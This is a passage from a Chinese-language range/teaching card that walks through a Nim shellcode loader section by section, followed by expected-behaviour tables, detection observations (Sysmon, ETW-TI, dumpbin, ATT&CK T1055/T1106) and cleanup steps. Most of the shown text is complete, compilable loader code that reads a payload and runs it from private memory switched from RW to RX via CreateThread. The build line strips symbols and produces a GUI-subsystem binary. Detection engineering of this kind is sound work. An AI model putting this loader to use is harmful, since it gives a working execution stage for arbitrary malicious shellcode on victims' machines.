    fail(kExitVerify, "E_VERIFY", "field type mismatch: " & key)
  return node[key].getStr()

proc checkSafePath(p, what: string) =
  # D02 第 2.1/2.4 节：路径 ≤260 字符，禁止 .. 越出工作目录与 NUL 截断。
  if p.len == 0 or p.len > kMaxPathLen:
    fail(kExitArg, "E_ARG", what & " path length invalid")
  if '\0' in p:
    fail(kExitArg, "E_ARG", what & " path contains NUL")
  if p.contains(".."):
    fail(kExitArg, "E_ARG", what & " path contains ..")

proc loadConfig(o: Options): Config =
  # 第一层：编译期默认宏，保证所有字段都有初值。
  result = Config(logLevel: CSKF_LOG_LEVEL_DEFAULT,
                  logFile: CSKF_LOG_FILE_DEFAULT,
                  shellcodeFile: CSKF_SHELLCODE_FILE_DEFAULT,
                  waitMs: o.waitMs)
  # 配置入口路径同样按 D02 优先级解析：--config > CSKF_CONFIG > CSKF_CONFIG_DEFAULT。
  let envCfg = getEnv("CSKF_CONFIG")
  let cfgPath = if o.configExplicit: o.configPath
                elif envCfg.len > 0: envCfg
                else: CSKF_CONFIG_DEFAULT
  let cfgExplicit = o.configExplicit or envCfg.len > 0
  checkSafePath(cfgPath, "config_file")
  # 第二层：可选 JSON 文件；只有出现合法对象时才覆盖宏默认值。
  let node = readJsonObject(cfgPath, cfgExplicit)
  if node.kind == JObject:
    let lv = jsonStringField(node, "log_level")
    if lv.len > 0: result.logLevel = lv
    let lf = jsonStringField(node, "log_file")
    if lf.len > 0: result.logFile = lf
    let sf = jsonStringField(node, "shellcode_file")
    if sf.len > 0: result.shellcodeFile = sf
  # 第三层：环境变量，空串视为未设置，不覆盖已合并的值。
  let envLevel = getEnv("CSKF_LOG_LEVEL")
  if envLevel.len > 0: result.logLevel = envLevel
  let envLog = getEnv("CSKF_LOG_FILE")
  if envLog.len > 0: result.logFile = envLog
  let envSc = getEnv("CSKF_SHELLCODE_FILE")
  if envSc.len > 0: result.shellcodeFile = envSc
  # 第四层：命令行选项优先级最高；--log-stderr 使日志不走文件层。
  if o.logLevel.len > 0: result.logLevel = o.logLevel
  if o.logFile.len > 0: result.logFile = o.logFile
  if o.shellcodeFile.len > 0: result.shellcodeFile = o.shellcodeFile
  if o.logToStderr: result.logFile = ""
  # 最终校验在合并之后执行，避免中间的非法值提前终止合法的高优先级覆盖。
  if result.logLevel notin ["DEBUG", "INFO", "WARN", "ERROR"]:
    fail(kExitArg, "E_ARG", "invalid log_level")
  checkSafePath(result.shellcodeFile, "shellcode_file")
  if not result.logToStderr:
    checkSafePath(result.logFile, "log_file")
```
条件：见卡头前提；`--config` 与 `CSKF_CONFIG` 指定的配置路径也须满足 ≤260 字符且不含 `..`（由 `loadConfig` 的 `checkSafePath` 校验）。
检测/噪声：无独立行为，随主流程（配置加载）触发；环境变量中的 `CSKF_*` 会出现在当前进程环境块中，不在日志里输出其值。

### 5. JSON Lines 日志输出与级别过滤

本段实现 `jsonQuote`、`utcStamp`、`levelRank` 与 `emitLog`，按 D02 第 4 节固定字段逐行输出，不新增扩展字段。写文件失败不影响主流程，只向 `stderr` 记一行提示，避免日志目标不可写时掩盖加载器本身的错误码。

```nim
## loader.nim 第 5/11 段：JSON Lines 日志输出与级别过滤
## 输入日志级别、事件名、结果码与可选数值字段；按 D02 第 4 节输出单行 JSON 对象。
proc jsonQuote(s: string): string =
  # 转义控制字符与 JSON 分隔符，保证 msg/err 中不会出现换行破坏 JSONL 结构。
  result = "\""
  for ch in s:
    case ch
    of '"': result.add("\\\"")
    of '\\': result.add("\\\\")
    of '\n': result.add("\\n")
    of '\r': result.add("\\r")
    of '\t': result.add("\\t")
    else:
      if ord(ch) < 0x20:
        result.add("\\u00" & toLowerAscii(toHex(ord(ch), 2)))
      else:
        result.add(ch)
  result.add('"')

proc utcStamp(): string =
  # RFC 3339 UTC 毫秒时间戳，固定带 Z，不使用本地时区。
  let t = now().utc()
  return t.format("yyyy-MM-dd'T'HH:mm:ss") & "." & align($t.millisecond, 3, '0') & "Z"

proc levelRank(l: string): int =
  # 数值越大越详细；低于配置级别的消息直接丢弃。
  case l
  of "DEBUG": return 0
  of "INFO": return 1
  of "WARN": return 2
  of "ERROR": return 3
  else: return 1

proc emitLog(cfg: Config, level, event: string, rc: int, msg: string,
             err = "", bytes = -1, durationMs = -1) =
  if levelRank(level) < levelRank(cfg.logLevel): return
  let shortMsg = if msg.len > 256: msg[0..255] else: msg  # D02 第 4.1 节：msg ≤256 字符
  var line = "{\"ts\":" & jsonQuote(utcStamp()) &
    ",\"level\":" & jsonQuote(level) &
    ",\"component\":" & jsonQuote(kComponent) &
    ",\"event\":" & jsonQuote(event) &
    ",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" & $rc &
    ",\"msg\":" & jsonQuote(shortMsg)
  if err.len > 0: line.add(",\"err\":" & jsonQuote(err))
  if bytes >= 0: line.add(",\"bytes\":" & $bytes)
  if durationMs >= 0: line.add(",\"duration_ms\":" & $durationMs)
  line.add('}')
  if cfg.logToStderr:
    stderr.writeLine(line)         # --app:gui 下需由父进程重定向才能看到
  else:
    try:
      let f = open(cfg.logFile, fmAppend)  # 追加写，不截断既有靶场记录
      try: f.writeLine(line)
      finally: close(f)
    except IOError, OSError:
      stderr.writeLine("log write failed: " & event)
```
条件：见卡头前提；`<LOG_FILE>` 的父目录须已存在，仅当前用户可读写。
检测/噪声：日志文件创建/追加会产生 Sysmon 11（FileCreate，取决于配置）与文件写审计；日志内容不写完整载荷、绝对路径或环境变量取值。

### 6. 离线自检与静态特征清单

`runSelftest` 只核对合并后的配置和路径形状，`printStaticFeatures` 输出编译产物的预期静态特征与观测方向；两者均不读 shellcode、不调用 `VirtualAlloc`/`VirtualProtect`/`CreateThread`。`--app:gui` 构建的 `echo` 输出需通过重定向或管道取得。

```nim
## loader.nim 第 6/11 段：离线自检与静态特征清单
## --selftest 与 --inspect 均为只读分支，不分配可执行内存、不创建线程。
proc runSelftest(cfg: Config, o: Options) =
  # 仅报告已合并的级别、日志目标与模式，不输出配置原文或路径下的任何字节。
  emitLog(cfg, "INFO", "selftest.begin", kExitOk, "offline config and path check")
  echo "selftest ok: log_level=", cfg.logLevel,
       " log_to_stderr=", cfg.logToStderr,
       " embedded_build=", defined(cskfEmbed),
       " embed_requested=", o.embedMode,
       " wait_ms=", cfg.waitMs
  emitLog(cfg, "INFO", "selftest.ok", kExitOk, "no memory write, no thread created")

proc printStaticFeatures(cfg: Config) =
  # 把清单行要求的静态特征转成可核对的清单，避免把构建指纹误判为恶意行为。
  emitLog(cfg, "INFO", "inspect.features", kExitOk, "static feature checklist printed")
  echo "build: nim c -d:release -d:danger --app:gui --opt:size --passC:-Os --passL:-s -o:loader.exe loader.nim"
  echo "image: large default binary (GC + Nim stdlib statically linked)"
  echo "symbols (unstripped): NimMain, nimFrame, nimGC; Nim version & compiler path strings"
  echo "pe: subsystem=GUI(2), no console; imports kernel32.dll: VirtualAlloc, VirtualProtect, CreateThread"
  echo "runtime: MEM_PRIVATE RW->RX, CreateThread; Sysmon 1; ETW Kernel-Process / Threat-Intelligence"
  echo "attack: T1055 (Process Injection), T1106 (Native API)"
```
条件：仅用于配置核对与静态特征教学；`--inspect` 打印的是本卡构建链的**预期**特征，实际产物需按「对应检测观测」核对。
检测/噪声：无独立行为，随 `--selftest`/`--inspect` 触发；`echo` 输出不是系统遥测，且进程仍会产生 Sysmon 1（ProcessCreate，记录命令行含 `--selftest`/`--inspect`）。

### 7. 编译期嵌入与运行期 shellcode 读取

本段给出两种载荷来源：以 `-d:cskfEmbed` 编译时，`embeddedShellcode` 通过 `staticRead(CSKF_SHELLCODE_BIN)` 在编译期把 `<SHELLCODE_BIN>` 读入镜像；否则 `loadShellcode` 读取 D02 `<SHELLCODE_FILE>` 运行期文件。两种来源都按 1 B–16 MiB 校验，并只把长度与前 16 字节十六进制写入日志，便于在不泄漏载荷的前提下核对输入。

```nim
## loader.nim 第 7/11 段：编译期嵌入与运行期 shellcode 读取
## 输入 Config 与 embed 开关；输出非空 seq[byte]（1 B..16 MiB），失败按 E_NOT_FOUND/E_PERM/E_VERIFY 退出。
proc embeddedShellcode(): string =
  # staticRead 在编译期执行：文件必须存在于编译工作目录，否则 nim c 直接报错。
  when defined(cskfEmbed):
    result = staticRead(CSKF_SHELLCODE_BIN)
  else:
    # 未启用 -d:cskfEmbed 时返回空串，由 loadShellcode 转为明确的 E_VERIFY。
    result = ""

proc hexPrefix(data: seq[byte], limit: int): string =
  # D02 第 4.3 节：日志只记前 16 字节十六进制，其余截断并另用 bytes 字段记总长度。
  let n = min(limit, data.len)
  result = ""
  for i in 0 ..< n:
    result.add(toHex(int(data[i]), 2))

proc loadShellcode(cfg: Config, embed: bool): seq[byte] =
  var raw: string
  if embed:
    raw = embeddedShellcode()
    if raw.len == 0:
      fail(kExitVerify, "E_VERIFY", "embedded shellcode empty; rebuild with -d:cskfEmbed")
  else:
    if not fileExists(cfg.shellcodeFile):
      fail(kExitArg, "E_NOT_FOUND", "shellcode file not found")
    try:
      raw = readFile(cfg.shellcodeFile)  # 运行期读取自备测试字节，不联网
    except IOError, OSError:
      fail(kExitPerm, "E_PERM", "shellcode file read denied")
  if raw.len == 0 or raw.len > kMaxShellcodeBytes:
    fail(kExitVerify, "E_VERIFY", "shellcode size out of range 1..16 MiB")
  # 转为 seq[byte] 后，sc.len 即为字节数，unsafeAddr sc[0] 指向首字节。
  result = newSeq[byte](raw.len)
  copyMem(addr result[0], unsafeAddr raw[0], raw.len)
```
条件：见卡头前提；`--embedded` 或未传 `--shellcode-file` 且以 `-d:cskfEmbed` 构建时走编译期字节；否则要求 `<SHELLCODE_FILE>` 可读且不含真实恶意代码。
检测/噪声：编译期嵌入使字节成为 PE 静态数据（YARA/字符串扫描可见）；运行期读取产生文件读与可能的 Sysmon 11（FileCreate/文件审计，取决于配置）；日志 `shellcode.loaded` 仅含长度与前 16 字节十六进制。

### 8. VirtualAlloc 与 copyMem 写入私有页

本段对应清单行的前两条调用：`VirtualAlloc(nil, sc.len.csize_t, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)` 与 `copyMem(buf, unsafeAddr sc[0], sc.len)`。分配失败按 `GetLastError()` 区分权限错误与内部错误；`releaseBuffer` 供后续保护切换失败时回收尚未执行的私有页。

```nim
## loader.nim 第 8/11 段：VirtualAlloc 与 copyMem 写入私有页
## 输入非空 seq[byte]；输出已填入字节的 RW 私有页指针；失败按 E_PERM/E_INTERNAL 退出。
proc errExitCode(e: int): int =
  # D02 第 5.1 节：ACCESS_DENIED(5) 与 INVALID_ADDRESS(487) 归权限不足，其余归内部错误。
  if e == 5 or e == 487: return kExitPerm
  return kExitOp

proc allocAndCopy(sc: seq[byte], cfg: Config): pointer =
  # MEM_COMMIT or MEM_RESERVE 一步提交私有页；PAGE_READWRITE 保证 copyMem 可直接写入。
  let buf = VirtualAlloc(nil, sc.len.csize_t, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
  if buf == nil:
    let e = int(GetLastError())
    if errExitCode(e) == kExitPerm:
      fail(kExitPerm, "E_PERM", "VirtualAlloc denied")
    fail(kExitOp, "E_INTERNAL", "VirtualAlloc failed")
  # copyMem 第三参数为字节数；sc[0] 存在性由 loadShellcode 的非空校验保证。
  copyMem(buf, unsafeAddr sc[0], sc.len)
  emitLog(cfg, "INFO", "mem.allocated", kExitOk,
          "MEM_PRIVATE RW buffer filled", bytes = sc.len)
  return buf

proc releaseBuffer(buf: pointer, cfg: Config) =
  # 仅在线程已退出或尚未创建时释放；MEM_RELEASE 需 dwSize=0，整块回收地址空间。
  if buf == nil: return
  if VirtualFree(buf, 0, MEM_RELEASE) == 0:
    emitLog(cfg, "WARN", "mem.release_failed", kExitOp, "VirtualFree failed")
  else:
    emitLog(cfg, "INFO", "mem.released", kExitOk, "MEM_PRIVATE buffer released")
```
条件：见卡头前提；当前进程可提交 `MEM_PRIVATE` 页，且 `sc` 已由 `loadShellcode` 保证非空。
检测/噪声：`NtAllocateVirtualMemory` 产生 `MEM_PRIVATE`、`PAGE_READWRITE` 区，ETW-TI `Microsoft-Windows-Threat-Intelligence`（需相应消费权限）可记录分配与调用栈；Sysmon 无通用「虚拟内存分配」事件，单看 Sysmon 不能证实本步骤。

### 9. VirtualProtect、CreateThread 与等待回收

本段完成清单行后三条调用：`var old: DWORD` + `VirtualProtect(..., PAGE_EXECUTE_READ, addr old)`、`CreateThread(nil, 0, cast[LPTHREAD_START_ROUTINE](buf), nil, 0, nil)`、`WaitForSingleObject(h, INFINITE)`。与清单中的 `discard` 写法不同，本教学实现显式检查返回值，超时或有界等待失败时关闭句柄并返回退出码 2，同时保留页供调用方判断是否可安全释放。

```nim
## loader.nim 第 9/11 段：VirtualProtect、CreateThread 与等待回收
## 输入 RW 私有页指针与长度；返回 0 表示线程正常结束，2 表示等待超时/失败。
proc executeInThread(buf: pointer, scLen: int, cfg: Config): int =
  # old 保存原保护值；清单行的 discard VirtualProtect 会忽略失败，这里显式检查。
  var old: DWORD = 0
  if VirtualProtect(buf, scLen.csize_t, PAGE_EXECUTE_READ, addr old) == 0:
    let e = int(GetLastError())
    emitLog(cfg, "ERROR", "mem.protect_failed", errExitCode(e),
            "VirtualProtect failed", err = "E_PERM: page protection change denied")
    fail(errExitCode(e), "E_PERM", "VirtualProtect failed")
  emitLog(cfg, "INFO", "mem.protected", kExitOk, "private page RW->RX")
  # 把数据指针转为线程入口：CreateThread 在当前进程内启动，不跨进程。
  let h = CreateThread(nil, 0, cast[LPTHREAD_START_ROUTINE](buf), nil, 0, nil)
  if h == nil:
    let e = int(GetLastError())
    if errExitCode(e) == kExitPerm:
      fail(kExitPerm, "E_PERM", "CreateThread denied")
    fail(kExitOp, "E_INTERNAL", "CreateThread failed")
  emitLog(cfg, "INFO", "thread.created", kExitOk, "thread started at private RX page")
  # 默认 INFINITE 与清单行一致；--wait-ms 提供有界等待以适配教学超时分支。
  let timeout = if cfg.waitMs < 0: INFINITE else: DWORD(cfg.waitMs)
  let wr = WaitForSingleObject(h, timeout)
  discard CloseHandle(h)           # 线程句柄不再需要，无论等待结果都先关闭
  if wr == WAIT_OBJECT_0:
    emitLog(cfg, "INFO", "thread.wait_ok", kExitOk, "shellcode thread finished")
    return kExitOk
  # 超时或 WAIT_FAILED 时不释放页：线程可能仍从该页取指执行。
  let why = if wr == 258: "E_TIMEOUT: shellcode thread did not finish" else: "E_TIMEOUT: WaitForSingleObject failed"
  emitLog(cfg, "ERROR", "thread.wait_failed", kExitOp, "wait did not complete", err = why)
  return kExitOp
```
条件：见卡头前提；`VirtualProtect` 不得被 EDR/CFG/ACG 策略拦截；自备测试桩应在 `--wait-ms` 期限内结束，否则不会回收该页。
检测/噪声：私有内存由 `PAGE_READWRITE`(0x04) 变为 `PAGE_EXECUTE_READ`(0x20) 是核心观测点（`VirtualQuery` 连续采样或 ETW-TI `NtProtectVirtualMemory`）；线程创建对应 `NtCreateThreadEx`/`CreateThread` 与 ETW `Microsoft-Windows-Kernel-Process` 线程事件；同进程 `CreateThread` 通常**不触发** Sysmon 8（仅 `CreateRemoteThread`）与 Sysmon 10（仅跨进程 `ProcessAccess`）。

### 10. 主流程编排与资源回收

`run` 按 `--help` → 配置合并 → `--selftest`/`--inspect` → 载荷读取 → `VirtualAlloc`/`copyMem` → `VirtualProtect`/`CreateThread`/`WaitForSingleObject` → 句柄与页回收的顺序组织整条链。若保护切换或线程创建抛错，先释放尚未执行的 RW 页再重抛，避免遗留私有可执行页。

```nim
## loader.nim 第 10/11 段：主流程编排与资源回收
## 输入命令行参数序列；输出 D02 退出码 0–4，受控 CardError 透传给 main。
proc run(args: seq[string]): int =
  let t0 = now()                   # 记录起点，仅在结束日志中输出耗时毫秒数
  let o = parseArgs(args)
  if o.help:
    usage()
    return kExitOk                 # --help 不读配置、不触碰内存
  let cfg = loadConfig(o)
  emitLog(cfg, "INFO", "config.loaded", kExitOk,
          "config merged: log_level=" & cfg.logLevel)
  if o.selftest:
    runSelftest(cfg, o)
    return kExitOk
  if o.inspect:
    printStaticFeatures(cfg)
    return kExitOk
  # -d:cskfEmbed 构建默认使用编译期字节；--embedded 可在构建时选择嵌入模式。
  let embed = o.embedMode or defined(cskfEmbed)
  let sc = loadShellcode(cfg, embed)
  emitLog(cfg, "INFO", "shellcode.loaded", kExitOk,
          "shellcode ready: prefix16=" & hexPrefix(sc, 16), bytes = sc.len)
  let buf = allocAndCopy(sc, cfg)
  var rc = kExitOk
  try:
    rc = executeInThread(buf, sc.len, cfg)
  except CardError:
    # 线程尚未成功启动，RW 页可安全释放；随后重抛由 main 统一记 fatal。
    releaseBuffer(buf, cfg)
    raise
  if rc == kExitOk:
    releaseBuffer(buf, cfg)        # 线程已结束，页不再被执行
  else:
    emitLog(cfg, "WARN", "mem.release_skipped", kExitOp,
            "thread may still reference page")
  emitLog(cfg, "INFO", "loader.done", rc, "loader finished",
          duration_ms = int((now() - t0).inMilliseconds))
  return rc
```
条件：见卡头前提；`--app:gui` 下 `usage`/`echo` 的输出需要重定向或管道才能查看。
检测/噪声：成功路径产生 `mem.allocated` → `mem.protected` → `thread.created` → `thread.wait_ok` → `mem.released` 日志及 `VirtualFree` 回收；`loader.done` 的 `rc` 与进程退出码一致，不含载荷内容。

### 11. main 入口与受控错误映射

`emitFatal` 即使发生在配置合并之前，也按 D02 第 4 节输出固定字段的 `fatal` 单行；`main` 捕获 `CardError` 直接透传退出码与短码，其余 `CatchableError` 归 `E_INTERNAL`（退出 2），不输出异常原文中可能包含的本机路径。

```nim
## loader.nim 第 11/11 段：main 入口与受控错误映射
## 程序入口；把 CardError 与未预期异常映射为 D02 退出码 0–4 并写 fatal 日志。
proc emitFatal(code: int, shortCode, detail: string) =
  # 配置未加载时也要输出 D02 固定字段；detail 只含短码与简短原因。
  let line = "{\"ts\":" & jsonQuote(utcStamp()) &
    ",\"level\":\"ERROR\",\"component\":" & jsonQuote(kComponent) &
    ",\"event\":\"fatal\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" & $code &
    ",\"msg\":\"aborted\",\"err\":" & jsonQuote(shortCode & ": " & detail) & "}"
  stderr.writeLine(line)

proc main(): int =
  try:
    return run(commandLineParams())
  except CardError as e:
    emitFatal(e.code, e.shortCode, e.msg)
    return e.code              # 受控错误按 D02 第 5.1 节原样透传
  except CatchableError:
    emitFatal(kExitOp, "E_INTERNAL", "unexpected error")
    return kExitOp             # 兜底不泄漏异常文本，避免带出本机路径

when isMainModule:
  quit(main())
```
条件：见卡头前提；作为 `nim c` 编译入口运行，不作为库导入。
检测/噪声：`fatal` 日志按 `CardError` 的 code/shortCode 或 `E_INTERNAL` 输出 rc=0–4，不写配置原文、载荷字节与绝对路径；`--help` 与 `--selftest` 不创建线程。

## 预期行为与失败分支

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法到 `stderr`，不读配置、不分配内存 | 0 | `E_OK` |
| `--selftest` | 只核对合并后的配置与路径形状，输出 `selftest ok: ...`；不读 shellcode、不调用 `VirtualAlloc`/`VirtualProtect`/`CreateThread` | 0 | `E_OK`（`selftest.begin`/`selftest.ok`） |
| `--inspect` | 打印本卡构建链的预期静态特征与观测方向清单，不执行载荷 | 0 | `E_OK`（`inspect.features`） |
| 正常嵌入模式（`-d:cskfEmbed` + `<SHELLCODE_BIN>`） | `staticRead` 字节 → `VirtualAlloc(RW)` → `copyMem` → `VirtualProtect(RX)` → `CreateThread` → `WaitForSingleObject(INFINITE)` → `CloseHandle`/`VirtualFree` | 0 | `E_OK`（`shellcode.loaded` → `mem.released`） |
| 正常运行期文件模式（`<SHELLCODE_FILE>`） | 读取自备测试文件，后续链同上；日志仅记长度与前 16 字节十六进制 | 0 | `E_OK`（`shellcode.loaded` → `mem.released`） |
| `--embedded` 但未以 `-d:cskfEmbed` 编译 | `embeddedShellcode()` 返回空串，进入空载荷校验，不改内存 | 3 | `E_VERIFY`（`fatal`） |
| `<SHELLCODE_FILE>` 不存在 / 读取被拒 / 空文件 / 超 16 MiB | 进入链之前拒绝，不改内存 | 1 / 3 / 4 | `E_NOT_FOUND` / `E_VERIFY` / `E_PERM` |
| `VirtualAlloc` 返回 `nil` | 按 `GetLastError()` 区分 ACCESS_DENIED(5)/INVALID_ADDRESS(487) 与其他错误，不执行 `copyMem` | 4 或 2 | `E_PERM` / `E_INTERNAL` |
| `VirtualProtect` 返回 0（如策略拦截 RW→RX） | 记 `mem.protect_failed`，由 `run` 的 `except CardError` 释放 RW 页，不创建线程 | 4 或 2 | `E_PERM` / `E_INTERNAL` |
| `CreateThread` 返回 `nil` | 记 `fatal` 并释放 RW 页，不进入等待 | 4 或 2 | `E_PERM` / `E_INTERNAL` |
| `WaitForSingleObject` 超时（`--wait-ms`）或 `WAIT_FAILED` | 关闭线程句柄，记 `thread.wait_failed` 与 `mem.release_skipped`，**不释放**可能仍被执行的页 | 2 | `E_TIMEOUT` |
| 自备测试桩调用 `ExitProcess` | 进程随线程结束而终止，`WaitForSingleObject`/`CloseHandle`/`VirtualFree` 与结束日志均不执行；由进程退出回收页与句柄 | 测试桩决定 | 无本程序结束日志 |
| 显式 `--config` 不存在或不可读 | 不继续合并，退出 1（拒绝访问退出 4） | 1 或 4 | `E_ARG` / `E_PERM` |
| JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB | 文件层拒绝 | 3 | `E_JSON` |
| 字段类型不符、`<LOG_LEVEL>` 非枚举、路径含 `..` 或超 260 字符、`--wait-ms` 越界或非整数 | 合并或校验阶段拒绝 | 1 或 3 | `E_ARG` / `E_VERIFY` |
| `<LOG_FILE>` 不可写 | 主流程继续，仅向 `stderr` 打印一次 `log write failed` 提示 | 由主流程决定 | 无 `E_*` 退出码变化 |

只读分支的预期 `stdout`（由源码静态推导，**未在本机编译运行**，`embedded_build` 取决于是否加 `-d:cskfEmbed`，`wait_ms=-1` 表示 `INFINITE`）：

```text
selftest ok: log_level=INFO log_to_stderr=true embedded_build=false embed_requested=false wait_ms=-1
build: nim c -d:release -d:danger --app:gui --opt:size --passC:-Os --passL:-s -o:loader.exe loader.nim
image: large default binary (GC + Nim stdlib statically linked)
symbols (unstripped): NimMain, nimFrame, nimGC; Nim version & compiler path strings
pe: subsystem=GUI(2), no console; imports kernel32.dll: VirtualAlloc, VirtualProtect, CreateThread
runtime: MEM_PRIVATE RW->RX, CreateThread; Sysmon 1; ETW Kernel-Process / Threat-Intelligence
attack: T1055 (Process Injection), T1106 (Native API)
```
条件：`--selftest` 与 `--inspect` 均只用于只读核对；`--app:gui` 构建的 `echo` 输出须重定向到文件或管道查看。
检测/噪声：只读分支不分配可执行内存、不创建线程；仍会产生 Sysmon 1（ProcessCreate）记录命令行含 `--selftest`/`--inspect`，属正常靶场噪声。

## 对应检测观测

以下观测点由本卡调用链与 D02 第 4 节日志字段静态推导；**本卡未编译、未运行、未采集实机事件**，规则名、阈值与字段落点**写卡时回填**。事件号与字段名以目标 Windows 版本 manifest 为准，可对照 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md) 与 [C2 流量与协议特征/检测映射](../../C2流量与协议特征/检测映射.md) 第 1 节观测层次表。

- **静态：可执行中 `NimMain` 符号与 Nim 运行时字符串**。未 strip 的默认产物包含 `NimMain`、`nimFrame`、`nimGC` 等符号，以及 `Nim` 版本字符串、编译器路径字符串（如生成 C 文件时记录的 nim 安装路径）。Windows 上可在 VS 开发者命令提示符用 `dumpbin /symbols <OUT_EXE> | findstr /i "NimMain nimFrame nimGC"`、`dumpbin /directives <OUT_EXE>` 与 `strings <OUT_EXE> | findstr /i "Nim nimFrame"` 核对；跨环境可用 `readelf -s`/`objdump -p` 或 YARA 对文本字符串做静态匹配。`-d:strip` 与 `--passL:-s` 会显著减少符号，但 Nim 版本字符串、标准库/GC 代码体积与导入表仍保留；因此“无 `NimMain`”不能证明不是 Nim 产物。对应规则名与阈值**写卡时回填**。
- **静态：体积与导入表不匹配**。Nim C 后端默认静态链接 GC 与标准库，即使只调用 `VirtualAlloc`/`VirtualProtect`/`CreateThread` 这几个 Win32 API，默认体积也明显大于同等功能的 C 加载器；`dumpbin /imports <OUT_EXE>` 可见 `KERNEL32.dll` 中的 `VirtualAlloc`、`VirtualProtect`、`CreateThread`（以及 `WaitForSingleObject`/`CloseHandle`/`VirtualFree`），并可见 `--app:gui` 对应的 `dumpbin /headers <OUT_EXE>` 中 `Subsystem = IMAGE_SUBSYSTEM_WINDOWS_GUI (2)`、无控制台。判据应组合「Nim 工具链字符串 + 小导入集合含 RW→RX 与线程三 API + GUI 子系统 + 体积分布」，单一特征误报高（Nim 编写的正当 GUI 工具同样具备前两项）。对应规则名与阈值**写卡时回填**。
- **运行期：私有内存由 RW 变 RX**。`VirtualAlloc(..., MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)` 建立 `MEM_PRIVATE` 页，`copyMem` 写入字节，`VirtualProtect(..., PAGE_EXECUTE_READ, addr old)` 把保护从 `PAGE_READWRITE`(0x04) 翻到 `PAGE_EXECUTE_READ`(0x20)，随后 `CreateThread` 从该页取指。可观测点：ETW-TI `Microsoft-Windows-Threat-Intelligence` 的 `NtAllocateVirtualMemory`/`NtProtectVirtualMemory` 事件（含 `BaseAddress`、`RegionSize`、`OldProtect`/`NewProtect` 与调用栈，字段随 build 变化且需 Anti-Malware PPL/LightProtection 消费权限）；对本进程周期性 `VirtualQuery` 或内存扫描可见 `MEM_PRIVATE` 可执行区出现非模块映射的代码页。Sysmon 没有通用「页保护切换」事件，不能凭「无 Sysmon 告警」判无行为。对应规则名与阈值**写卡时回填**。
- **运行期：Sysmon 1/8/10 与线程创建的作用域**。`Sysmon 1`（`ProcessCreate`：`Image`、`CommandLine`、`ParentImage`、`Hashes`）记录 `<OUT_EXE>` 的启动与命令行（若含 `--config`/`--shellcode-file`），安全日志 4688 在启用命令行审计时同样可见；`Sysmon 8`（`CreateRemoteThread`）与 `Sysmon 10`（`ProcessAccess`，`GrantedAccess` 含 `PROCESS_VM_WRITE`/`PROCESS_VM_OPERATION`）**只针对跨进程操作**，本卡在当前进程内 `CreateThread` 通常不产生 8/10，二者是「同一加载链被改造成远程注入」时的对照观测，不能因缺 8/10 排除同进程加载。同进程线程创建对应内核 ETW `Microsoft-Windows-Kernel-Process` 线程创建/退出事件与 ETW-TI `NtCreateThreadEx`（字段以目标 build 为准），其起始地址为非模块私有地址时是强线索。对应规则名与阈值**写卡时回填**。
- **ATT&CK 回填与误报边界**：清单行给出 **`T1055` Process Injection**（<https://attack.mitre.org/techniques/T1055/>；私有内存写入后切 RX 并以此地址创建线程，本卡为同进程自注入形态）与 **`T1106` Native API**（<https://attack.mitre.org/techniques/T1106/>；直接调用 Win32/本机内存与线程 API 完成执行，不依赖 `LoadLibrary`），另可关联 `T1620` Reflective Code Loading 作机制对照。误报面：Nim 编写的正当 GUI 工具、JIT/热补丁运行时、自带加载器的测试程序都可能命中部分静态特征；应先以静态指纹缩小范围，再与「私有页 RW→RX + 非模块入口线程 + 进程谱系」做多源关联。库内本卡专属 Sigma/Suricata/YARA 规则条目**写卡时回填**，规则目录见 [Sigma 规则 README](../../../../检测响应/Sigma规则/README.md) 与 [YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md)。

静态核对命令与预期字段汇总（命令在隔离靶机对自建 `<OUT_EXE>` 执行，不接触第三方文件）：

| 观测对象 | 核对命令（Windows，VS 开发者命令提示符） | 预期线索 | 主要误报 |
| --- | --- | --- | --- |
| Nim 符号 | `dumpbin /symbols <OUT_EXE> \| findstr /i "NimMain nimFrame nimGC"` | 未 strip 时命中 `NimMain`、`nimFrame`、`nimGC` 等符号 | 任何 Nim 编译产物 |
| Nim 版本与编译器路径字符串 | `strings <OUT_EXE> \| findstr /i "Nim nimFrame"` | `Nim` 版本字符串与编译器路径字符串 | 打包器附带 Nim 运行时的正当程序 |
| 导入表 | `dumpbin /imports <OUT_EXE>` | `KERNEL32.dll` 含 `VirtualAlloc`、`VirtualProtect`、`CreateThread`（另有等待与句柄/页释放函数） | 正当加载器、JIT、自检工具 |
| 子系统与体积 | `dumpbin /headers <OUT_EXE> \| findstr /i "subsystem"` | `IMAGE_SUBSYSTEM_WINDOWS_GUI (2)`；默认构建体积含 GC 与标准库，大于同等 C 加载器 | 所有 Nim GUI 程序 |

证据状态：`文档核对`。以上字段来自 Win32 API 语义、Nim C 后端工具链特征与 D02 日志/退出码约定；未在本机编译，未采集 `dumpbin`、`strings`、Sysmon、ETW 或 `VirtualQuery` 实机输出，也未验证规则命中率与误报率。靶场实测时应记录工具版本、构建开关（含是否 strip）与采集前提，再回填规则名与阈值。

## 清理与回滚

- 程序内正常清理：`executeInThread` 在 `WaitForSingleObject` 返回后无条件 `CloseHandle(h)`；`run` 只在线程正常结束或线程尚未创建时调用 `VirtualFree(buf, 0, MEM_RELEASE)`；等待超时时记 `mem.release_skipped` 并保持页不释放，随后进程退出由操作系统回收。程序不写注册表、不建服务、不创建计划任务、不打开监听端口，无需系统级回滚。
- 删除编译产物与临时文件：删除 `<OUT_EXE>` 及 Nim 缓存目录 `nimcache`、`.o` 中间文件、编译期 `<SHELLCODE_BIN>` 与运行期 `<SHELLCODE_FILE>` 指向的自备测试字节、临时 `cskf.json` 与 `<LOG_FILE>`（`./cskf.jsonl`）；核对仓库中只保留本卡 Markdown，无二进制、日志或配置残留。
